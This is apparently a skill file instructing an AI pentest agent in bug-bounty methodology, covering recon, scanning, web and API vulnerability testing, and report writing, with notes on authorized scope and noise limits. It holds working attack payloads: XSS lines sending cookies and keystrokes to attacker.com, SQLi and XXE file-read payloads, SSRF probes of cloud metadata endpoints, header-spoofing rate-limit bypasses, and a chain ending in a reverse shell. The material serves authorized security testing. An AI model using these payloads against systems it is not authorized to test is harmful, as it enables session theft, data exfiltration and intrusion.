---
name: bug-bounty-hunting
description: Invoke this skill when running a general end-to-end web/API/cloud vulnerability-hunting pass against a target — recon through exploitation testing (XSS, SQLi, SSRF, IDOR, XXE, auth/JWT/GraphQL abuse, cloud storage misconfig, subdomain takeover) and bounty-program-style reporting/severity triage — as the platform-agnostic overview; defer to the dedicated per-technique skills (api-recon/api-security, active-directory-attacks, external-recon, etc.) for depth once a specific surface is in play.
trigger: bug bounty, bug hunting, bounty hunting, hackerone, bugcrowd, web vulnerabilities, recon, subdomain enumeration, vulnerability chaining, responsible disclosure, bounty platform, xss hunting, sqli hunting, ssrf, idor, subdomain takeover
---

# Bug Bounty Hunting

**Context**: ARTEX's current default engagement is Acme Foods' own internal/external testing under direct
authorization, not public bounty-program hunting (see this repo's CLAUDE.md "Engagement History" — the Coupang
HackerOne pilot is paused, not the active mode). The platform-overview and "maximizing payouts" content below
remains accurate reference methodology for if a public bounty-program engagement resumes; for a Acme-owned target
there is no program/payout angle, just the recon→exploitation→report techniques further down.

**Boundary / overlap with other skills**: this file is a broad, platform-agnostic methodology overview spanning
recon through exploitation in one document, unlike the stricter recon-only/exploitation-only split used elsewhere in
this repo. Where a phase below overlaps a more specific skill, treat that skill as authoritative for depth and use
this file for the general checklist: **api-recon**→**api-security** for REST/GraphQL/WebSocket API work,
**external-recon**/**dns-recon** for subdomain/asset discovery, **active-directory-attacks** for AD-specific
findings, **ssrf-url-bypass** for SSRF bypass payload detail, **http-request-smuggling** for smuggling-class bugs,
**brute-force** for credential attacks, and **bug-bounty-automation** for ARTEX's own task/scope/reporting mechanics
on a bounty-style engagement.

**Environment note**: commands below were originally written with a `wsl <command>` prefix for a different
Windows workstation's WSL distro — stripped throughout, since ARTEX's container already *is* the Linux
environment; run each command directly. `amass`, `gobuster`, `dirb`, `nikto`, `wfuzz`, `gh` (GitHub CLI), and
`aws`/`az` CLIs are **not** confirmed pre-installed in ARTEX — `nmap`, `httpx`, `ffuf`, `dalfox`, `sqlmap`,
`nuclei`, and `subfinder` are, and cover most of the same ground (prefer `ffuf` over `gobuster`/`wfuzz`/`dirb`,
`subfinder`+`httpx` over `amass`). `arjun` is pip-installable if needed.

## Bounty Platform Overview

### Top Bug Bounty Platforms

#### HackerOne
- **URL**: https://hackerone.com
- **Top Programs**: Google, Microsoft, GitHub, PayPal, Uber
- **Payout Range**: $100 - $250,000+
- **Best For**: Enterprise programs with mature security teams

#### Bugcrowd
- **URL**: https://bugcrowd.com
- **Top Programs**: Tesla, OpenAI, Fitbit, Mozilla
- **Payout Range**: $50 - $100,000+
- **Best For**: Mid-size companies and startups

#### Intigriti
- **URL**: https://www.intigriti.com
- **Top Programs**: European companies, fintech
- **Payout Range**: €50 - €50,000+
- **Best For**: GDPR-focused European targets

#### Synack
- **URL**: https://www.synack.com
- **Access**: Invite-only
- **Payout Range**: $100 - $500,000+
- **Best For**: High-value targets with vetting process

#### YesWeHack
- **URL**: https://yeswehack.com
- **Top Programs**: French/European companies
- **Payout Range**: €50 - €20,000+
- **Best For**: European market specialization

## Reconnaissance Phase

### Subdomain Enumeration

#### Passive Recon
```bash
# Amass - comprehensive subdomain discovery
amass enum -passive -d target.com -o subdomains.txt

# Subfinder - fast passive enumeration
subfinder -d target.com -silent -o subdomains.txt

# Certificate Transparency logs
curl -s "https://crt.sh/?q=%.target.com&output=json" | jq -r '.[].name_value' | sort -u
```

#### Active Recon
```bash
# DNS brute-forcing with massdns
massdns -r resolvers.txt -t A -o S -w results.txt subdomains.txt

# Permutation scanning
dnsgen -f subdomains.txt | massdns -r resolvers.txt -t A -o S -w permutations.txt
```

### Port Scanning & Service Discovery

```bash
# Fast port scan with nmap
nmap -T4 -Pn -sS -p- --open -iL targets.txt -oA nmap_scan

# Service fingerprinting
nmap -sV -sC -p 80,443,8080,8443 -iL targets.txt

# Web server detection
httpx -l subdomains.txt -title -tech-detect -status-code -o httpx_results.txt
```

### Content Discovery

```bash
# Directory brute-forcing
ffuf -u https://target.com/FUZZ -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -mc 200,301,302,403

# Parameter discovery
arjun -u https://target.com/api/endpoint -m GET

# JavaScript analysis for endpoints
cat target.js | grep -Eo "(http|https)://[a-zA-Z0-9./?=_-]*" | sort -u
```

### GitHub Reconnaissance

```bash
# GitHub dork for secrets
gh api search/code -q "org:targetorg password OR apikey OR token" --paginate

# Git leak scanning (legacy TruffleHog v2/"truffleHog classic" flags shown here; current TruffleHog v3 uses a
# different command shape — `trufflehog git <url> --results=verified` — see google-dorking's Section 7.2 for v3
# syntax; either way, the binary isn't confirmed pre-installed in ARTEX — fetch the release tarball via curl/wget)
trufflehog git https://github.com/target/repo.git --results=verified
```

## Vulnerability Testing

### Web Application Vulnerabilities

#### Cross-Site Scripting (XSS)
```bash
# XSS fuzzing with dalfox
dalfox url https://target.com/search?q=FUZZ --blind https://your-burp-collaborator.com

# DOM XSS detection
cat target.js | grep -i "innerHTML\|document.write\|eval"
```

**High-Impact XSS Payloads:**
```javascript
// Steal cookies
<script>fetch('https://attacker.com?c='+document.cookie)</script>

// Keylogger
<script>document.onkeypress=function(e){fetch('https://attacker.com?k='+e.key)}</script>

// Account takeover via CSRF
<script>fetch('/api/change-email',{method:'POST',body:JSON.stringify({email:'attacker@evil.com'})})</script>
```

#### SQL Injection
```bash
# SQLMap automated testing
sqlmap -u "https://target.com/product?id=1" --batch --random-agent --level=3 --risk=2

# Manual boolean-based blind SQLi
' OR 1=1--
' OR 'a'='a
1' UNION SELECT NULL,NULL,NULL--
```

**Time-Based Blind SQLi:**
```sql
' OR IF(1=1, SLEEP(5), 0)--
' OR pg_sleep(5)--  -- PostgreSQL
'; WAITFOR DELAY '00:00:05'--  -- MSSQL
```

#### Server-Side Request Forgery (SSRF)

**No OOB/blind-SSRF collaborator is configured in ARTEX today** (see repo CLAUDE.md and `api-security`'s own
Phase 5 note) — `interactsh-client` needs a reachable Interactsh server to receive callbacks, and nothing is stood
up for that here. Don't spend turns retrying a blind-SSRF probe expecting a callback that cannot arrive; only pursue
SSRF findings verifiable in-band (response reflects fetched content, a timing/error differential, a redirect that is
itself the proof), or record it as a hypothesis needing operator-provided OOB infrastructure.

```bash
# SSRF fuzzing with interactsh — only if a real Interactsh/Burp-Collaborator-style server is stood up first
interactsh-client

# Test SSRF endpoint
curl -X POST https://target.com/fetch -d '{"url":"http://169.254.169.254/latest/meta-data/"}'

# Cloud metadata endpoints
http://169.254.169.254/latest/meta-data/  # AWS
http://metadata.google.internal/computeMetadata/v1/  # GCP
http://169.254.169.254/metadata/instance?api-version=2021-02-01  # Azure
```

#### Insecure Direct Object Reference (IDOR)
```python
# Automated IDOR testing
import requests

base_url = "https://target.com/api/user/"
for uid in range(1000, 2000):
    r = requests.get(f"{base_url}{uid}", headers={"Authorization": "Bearer YOUR_TOKEN"})
    if r.status_code == 200:
        print(f"[+] Accessible: {uid}")
```

#### XML External Entity (XXE)
```xml
<!-- XXE payload for file read -->
<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<data>&xxe;</data>

<!-- XXE for SSRF -->
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">]>
<data>&xxe;</data>
```

### API Security Testing

#### Authentication & Authorization
```bash
# JWT token analysis
echo "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9..." | base64 -d

# Test for broken authentication
curl -X POST https://api.target.com/admin/users -H "Authorization: Bearer USER_TOKEN"

# Mass assignment testing
curl -X POST https://api.target.com/register -d '{"username":"test","isAdmin":true}'
```

#### GraphQL Exploitation
```graphql
# Introspection query
{
  __schema {
    queryType { name }
    mutationType { name }
    types { name fields { name } }
  }
}

# IDOR via GraphQL
{
  user(id: 1337) {
    email
    password
    ssn
  }
}
```

#### API Rate Limiting Bypass
```python
# Bypass rate limiting with IP rotation
headers = {
    'X-Forwarded-For': '1.2.3.4',
    'X-Real-IP': '1.2.3.5',
    'X-Originating-IP': '1.2.3.6'
}
requests.post('https://api.target.com/login', headers=headers)
```

### Cloud Security Misconfigurations

#### AWS S3 Bucket Testing
```bash
# Check for public S3 buckets
aws s3 ls s3://target-bucket --no-sign-request

# Test for bucket takeover
aws s3 ls s3://nonexistent-bucket --no-sign-request
# If error: "NoSuchBucket" -> register the bucket
```

#### Azure Blob Storage
```bash
# Check public blob containers
curl https://targetaccount.blob.core.windows.net/public?restype=container&comp=list

# Enumerate blob storage
az storage blob list --account-name targetaccount --container-name public --auth-mode login
```

#### Subdomain Takeover
```bash
# Detect dangling DNS records
subjack -w subdomains.txt -t 50 -timeout 30 -ssl -c fingerprints.json -o takeover.txt

# Common takeover services
# - GitHub Pages (CNAME to *.github.io)
# - Azure (CNAME to *.azurewebsites.net)
# - AWS S3 (CNAME to *.s3.amazonaws.com)
# - Heroku (CNAME to *.herokuapp.com)
```

## Advanced Techniques

### Vulnerability Chaining

**Example 1: IDOR → Account Takeover**
```
1. Find IDOR in /api/user/{id}/profile (read any user profile)
2. Leak email via IDOR
3. Use email enumeration to confirm account exists
4. Password reset flow has no rate limiting
5. Chain: IDOR + Email Leak + Rate Limit Bypass = Account Takeover
```

**Example 2: SSRF → RCE**
```
1. SSRF in /api/fetch endpoint
2. Access internal Jenkins at http://10.0.0.5:8080
3. Jenkins has script console accessible
4. Execute Groovy reverse shell
5. Chain: SSRF + Internal Service Exposure + RCE = Full Compromise
```

### Burp Suite Automation (reference only — not available in ARTEX)

Burp Suite is not installed in ARTEX's container and isn't a realistic runtime fetch (GUI/Java app, needs a
license). The extension pattern below is kept as a reference for what this kind of passive IDOR-detection pass
looks like conceptually; in ARTEX, do the equivalent with plain `curl`/`jq` response diffing between two sessions
(see **api-security** Phase 3's two-session replay checklist) instead of a Burp extension.

```python
# Burp Suite extension: Auto-detect IDOR (conceptual reference, not runnable here)
from burp import IBurpExtender, IHttpListener

class BurpExtender(IBurpExtender, IHttpListener):
    def processHttpMessage(self, toolFlag, messageIsRequest, messageInfo):
        if not messageIsRequest:
            response = messageInfo.getResponse()
            if b'"userId":' in response:
                print("[!] Potential IDOR - User ID in response")
```

### Race Condition Exploitation

**Caution**: 50 concurrent threads against a production endpoint is a load pattern, not a race-condition test, and
exceeds this repo's default noise profile (`quiet`, 2 req/s/host) and `api-security`'s own guidance ("a handful of
concurrent requests, never load tools"). Scope a TOCTOU race test down to the minimum concurrency that actually
proves the race (often 2-5 simultaneous requests is enough) and confirm it against the engagement's written impact
budget before running anything close to the count below.

```python
# Exploit race condition in coupon redemption — scale concurrency down (see caution above) before running
import requests
import threading

def redeem_coupon():
    requests.post('https://target.com/redeem', data={'coupon': 'DISCOUNT50'})

threads = []
for i in range(5):  # keep this small — see caution above, this is not a load test
    t = threading.Thread(target=redeem_coupon)
    threads.append(t)
    t.start()

for t in threads:
    t.join()
```

## Reporting & Disclosure

### High-Quality Report Template

```markdown
## [Vulnerability Title] - [Severity]

**Reporter**: Your Name
**Program**: Target Bug Bounty Program
**Date**: YYYY-MM-DD

### Summary
One-line description of the vulnerability.

### Description
Detailed explanation of the vulnerability, including:
- Where it exists (endpoint, parameter, feature)
- Why it exists (root cause)
- Business impact

### Steps to Reproduce
1. Navigate to https://target.com/vulnerable-endpoint
2. Intercept request in Burp Suite
3. Modify parameter X to value Y
4. Observe [unauthorized access / data leak / RCE]

### Proof of Concept
```http
POST /api/admin/delete-user HTTP/1.1
Host: target.com
Authorization: Bearer LOW_PRIVILEGE_TOKEN

{"userId": 1}
```

### Impact
- Unauthorized access to admin functionality
- Data breach affecting X users
- Potential for account takeover

### Remediation
- Implement proper authorization checks
- Validate user permissions server-side
- Add rate limiting to sensitive endpoints

### Supporting Evidence
[Attach screenshots, videos, or exploit code]
```

### Severity Assessment (CVSS)

**Critical (9.0-10.0)**
- RCE with no authentication
- Mass data breach
- Account takeover of admin accounts

**High (7.0-8.9)**
- SQL injection with data exfiltration
- Authentication bypass
- Privilege escalation to admin

**Medium (4.0-6.9)**
- XSS requiring user interaction
- IDOR with limited impact
- Information disclosure

**Low (0.1-3.9)**
- Self-XSS
- Low-impact information disclosure
- Clickjacking without sensitive actions

## Automation & Tooling

### Recon Automation Script

```bash
#!/bin/bash
# Bug bounty recon pipeline

DOMAIN=$1

echo "[*] Starting recon for $DOMAIN"

# Subdomain enumeration
echo "[+] Enumerating subdomains..."
amass enum -passive -d $DOMAIN -o subdomains.txt
subfinder -d $DOMAIN -silent >> subdomains.txt
sort -u subdomains.txt -o subdomains.txt

# Probe for live hosts
echo "[+] Probing for live hosts..."
httpx -l subdomains.txt -o live_hosts.txt

# Port scanning
echo "[+] Port scanning..."
nmap -iL live_hosts.txt -T4 -Pn -p- --open -oA nmap_scan

# Content discovery
echo "[+] Running content discovery..."
while read url; do
    ffuf -u $url/FUZZ -w /usr/share/wordlists/dirb/common.txt -mc 200,301,302,403 -o ffuf_$url.json
done < live_hosts.txt

# Vulnerability scanning
echo "[+] Running nuclei templates..."
nuclei -l live_hosts.txt -t ~/nuclei-templates/ -severity high,critical -o nuclei_results.txt

echo "[*] Recon complete!"
```

### Required Tools Installation

`subfinder`, `httpx`, `nuclei`, and `ffuf` are already pre-installed in ARTEX's container — skip installing them.
`assetfinder`, `amass`, `dirb`, `gobuster`, `nikto`, and `wfuzz` are **not** pre-installed, and ARTEX has no
confirmed Go toolchain for `go install` to work at runtime; if one of these is genuinely needed, fetch a release
binary via `curl`/`wget` rather than assuming the commands below work as-is. Prefer the pre-installed equivalents
instead where possible (`ffuf` for `gobuster`/`wfuzz`/`dirb`'s role, `subfinder`+`httpx` for `amass`'s role).

```bash
# Reference only — not confirmed to work unmodified in ARTEX's container, see note above
go install -v github.com/projectdiscovery/subfinder/v2/cmd/subfinder@latest
go install -v github.com/projectdiscovery/httpx/cmd/httpx@latest
go install -v github.com/projectdiscovery/nuclei/v3/cmd/nuclei@latest   # v2 is end-of-life; current major is v3
go install -v github.com/ffuf/ffuf/v2@latest
go install -v github.com/tomnomnom/assetfinder@latest

# apt install requires root/sudo and package availability that aren't confirmed either
sudo apt install amass nmap sqlmap dirb gobuster nikto wfuzz
```

## Bug Bounty Best Practices

### Do's
✅ Read the program scope carefully  
✅ Test only in-scope assets  
✅ Report duplicates if you found them independently  
✅ Provide clear reproduction steps  
✅ Include impact assessment  
✅ Be patient with triage times  
✅ Respect rate limits and infrastructure  

### Don'ts
❌ Test out-of-scope assets  
❌ Perform denial-of-service attacks  
❌ Access other users' data without permission  
❌ Social engineer employees  
❌ Disclose vulnerabilities publicly before resolution  
❌ Submit low-quality or spam reports  

## Out of Scope for ARTEX: Pushing Findings into the Defensive Stack

This section originally described pushing a discovered IOC into Microsoft Defender for Endpoint and creating a
Sentinel hunting query via PowerShell + a Graph token from a different machine's `SecureCredentialManager` DPAPI
vault, against the live Acme Sentinel workspace. None of that applies here: ARTEX's container has no Defender/
Graph/Sentinel credentials, no PowerShell, and pushing IOCs into the client's own SOC tooling isn't an offensive
pentest agent's job in the first place — that's the Engineer workspace's (separate) defensive responsibility, not
ARTEX's. If a confirmed ARTEX finding genuinely represents an indicator worth feeding to the defensive side (e.g. a
domain used mid-engagement that should be watchlisted), flag it to the operator in the finding write-up rather than
attempting to call Defender/Sentinel APIs directly from here. ARTEX's own reporting path is the structured markdown
report under `reports/` described in this repo's CLAUDE.md, not a SIEM API call.

## Income & Strategy

### Maximizing Bounty Payouts

**Focus Areas (High Payout):**
1. **Authentication & Authorization**: Bypass, privilege escalation
2. **RCE & Arbitrary File Upload**: Direct system compromise
3. **IDOR in Sensitive Endpoints**: Payment data, PII access
4. **API Security**: Mass assignment, GraphQL injection
5. **Vulnerability Chaining**: Multiple low-severity → critical impact

**Time Investment:**
- 20% recon
- 30% manual testing
- 30% automation & scripting
- 20% reporting & communication

**Target Selection:**
- New programs (less competition)
- Large attack surface (SaaS, API-heavy products)
- Programs with fast response times
- Companies with mature security cultures

## Related Skills

- **[penetration-testing-wsl](../penetration-testing-wsl/SKILL.md)** - Security testing tools and techniques
- **[zero-day-research](../zero-day-research/SKILL.md)** - Advanced vulnerability discovery
